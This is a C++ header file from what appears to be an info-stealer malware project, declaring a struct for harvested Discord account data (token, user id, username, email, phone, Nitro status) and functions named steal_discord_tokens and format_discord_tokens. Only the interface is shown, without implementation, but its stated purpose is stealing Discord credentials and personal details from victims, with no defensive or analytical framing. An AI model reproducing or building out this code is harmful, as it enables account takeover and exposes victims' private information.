// stealer/discord_token.hpp
#pragma once
#include <string>
#include <vector>

namespace stealer {

struct DiscordToken {
    std::string client_name;
    std::string token;
    std::string user_id;
    std::string username;
    std::string email;
    std::string phone;
    bool        has_nitro  = false;
    int         nitro_type = 0;
};

std::vector<DiscordToken> steal_discord_tokens();
std::string               format_discord_tokens(const std::vector<DiscordToken>& tokens);

} // namespace stealer